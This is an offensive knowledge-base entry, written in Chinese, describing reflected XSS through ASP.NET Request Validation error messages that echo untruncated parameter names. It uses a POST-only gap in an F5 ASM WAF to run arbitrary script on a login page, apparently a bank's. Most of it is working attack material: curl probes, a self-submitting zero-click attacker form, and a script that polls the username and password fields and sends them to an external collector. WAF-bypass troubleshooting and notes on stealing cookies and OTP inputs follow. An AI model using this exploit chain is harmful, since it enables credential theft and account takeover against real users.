# ASP.NET Request Validation 反射「参数名」不截断 → 零点击任意 JS + 凭证窃取

## 0. 一句话

`Request Validation` 的拒绝消息同时回显参数**名**与参数**值**，但多数实现只对值做 20 字符预览，对名不做截断。
把整段 `<script>…</script>` 作为查询参数名，配合「ASM 查询串签名只挂 GET」的缺口用 POST 投递，
即可在真实登录页零点击执行**任意长度** JS，直接读取受害者随后输入的账号口令。

## 1. 前置条件

- 源站 ASP.NET WebForms（IIS，响应含 `__VIEWSTATE`/`__EVENTVALIDATION`），存在把 Request Validation 错误写进页面的分支，典型文案：
  `A potentially dangerous Request.QueryString value was detected from the client (KEY="VALUE").`
- 前置边缘（本例 F5 BIG-IP ASM）对查询串的内容签名只在 GET 上生效；被拦特征 `200 / 9819B / title「Solicitud Rechazada」`，响应头无源站痕迹。
- 匿名可达，无需账号/会话/Cookie。
- 本机有 fake-ip/企业代理时必须 `curl --noproxy '*'`；老 TLS 套件站点用 `SECLEVEL=1`；≥2s/请求。

## 2. 三条对照（判据全在这里）

### 2.1 GET 被边缘拦（证明缺口是方法维）

```bash
curl -sk --noproxy '*' -o g.html -w '%{http_code} %{size_download}\n' \
  'https://<HOST>/<APP>/login/login.aspx?zzq=%3Ca%20onclick%3Dalert(1)%3E'
grep -o '<title>[^<]*</title>' g.html
# 期望 200 / 9819 / Solicitud Rechazada
```

### 2.2 POST + 参数名载荷 直达源站，且参数名完整未截断

```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'zzq=1' \
  'https://<HOST>/<APP>/login/login.aspx?%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E=%3Ci%3E' \
  -o p.html -w '%{http_code} %{size_download}\n'
grep -o 'secLogin_lblError[^<]*' p.html
```

期望片段（完整标签，未被截断）：

```
A potentially dangerous Request.QueryString value was detected from the client (<script>alert(document.domain)</script>="<i>").
```

对照注意：同一个消息里**值**仍按惯例只预览 20 字符（`="<i>"` 很短所以看不出，换成 40 字符的值即可验证），
但**名**是整段原样输出 —— 这就是本原语的全部价值。

### 2.3 请求体里塞 <script> 仍被 9819 拦

```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'zzq=<script>alert(1)</script>' -o b.html -w '%{http_code} %{size_download}\n' \
  'https://<HOST>/<APP>/login/login.aspx'
# 期望仍是 9819 → 缺口只在查询串维度，不要在 body 上试
```

## 3. 零点击投递（攻击者页面）

```html
<form method="POST"
      action="https://<HOST>/<APP>/login/login.aspx?%3Cscript%3Ewindow.__xss%3Ddocument.domain%3Bdocument.title%3D%27XSS-OK%3A%27%2Bdocument.domain%3C%2Fscript%3E=%3Ci%3E">
  <input name="zzq" value="1">
</form>
<script>document.forms[0].submit()</script>
```

浏览器侧判据（Playwright/Chromium）：

```js
document.title          // 'XSS-OK:<HOST>'
window.__xss            // '<HOST>'
```

不需要点击：参数名里的 `<script>` 在初始 HTML 解析期就执行。
**坑**：出错页 `readyState` 停在 `interactive`，`load` 事件不触发 —— 挂在 `window.onload` 上的载荷不会跑，
必须解析即执行，或用 `setInterval` 轮询。

## 4. 凭证窃取（真实登录页 = 钓鱼页面就是银行自己）

```html
<script>
setInterval(function(){
  var u = document.getElementById('secLogin_userName_text'),
      p = document.getElementById('secLogin_password_text');
  if (u && p && u.value && p.value) {
    new Image().src = 'https://<COLLECTOR>/collect?u=' + encodeURIComponent(u.value) +
                      '&p=' + encodeURIComponent(p.value);
  }
}, 500);
</script>
```

作为查询参数名整体 URL 编码后投递。收集端日志应出现：

```
/collect?u=<DEMO_USER>&p=<DEMO_PASS>
```

要点：

- 字段 id 因产品而异，先打开正常登录页读真实 DOM，不要照抄本例。
- `new Image().src` / `navigator.sendBeacon` 免 CORS；用 `fetch` 则收集端必须回 `Access-Control-Allow-Origin`。
- 同理可窃 Cookie（若非 HttpOnly）、localStorage、页面 DOM/OTP 输入框。

## 5. 失败排查

| 现象 | 原因 / 处置 |
|---|---|
| POST 仍 9819 | 该策略对 POST 查询串也签名；缺口非通用，改试畸形 multipart 体签名 fail-open，或换 vhost |
| 参数名被截成 20 字符 + `...` | 该实现对名也截断，本原语不成立；退回值侧技巧（`<svg onload=alert()>` 恰好 20） |
| 有回显但脚本不执行 | 被 HTML 编码/写进属性上下文；或 CSP 禁内联（本例无 CSP） |
| `window.onload` 载荷不跑 | 错误页不触发 load，改立即执行或 setInterval |
| 200 但内容像代理页 | 漏 `--noproxy '*'`；或 TLS 握手失败需 `SECLEVEL=1` |
| 外带无请求 | 收集端 CORS/证书问题，换 `new Image()` 或 sendBeacon |

## 6. 与已有条目的关系

- KB 1157 `f5-asm-post-only-querystring-aspnet-request-validation-refle`：同一站点的**值**反射，受 20 字符限制，需一次点击。本条目是**名**反射、无长度限制、零点击，二者不合并。
- KB 1152：纯方法维 WAF 缺口，无 sink、无执行证据。
- KB 1162：值侧 20 字符的 `<svg onload>` / `<base href>` 技巧，仍受 20 字符约束。
- KB 965：请求体签名 fail-open，与查询串维度无关，别混用。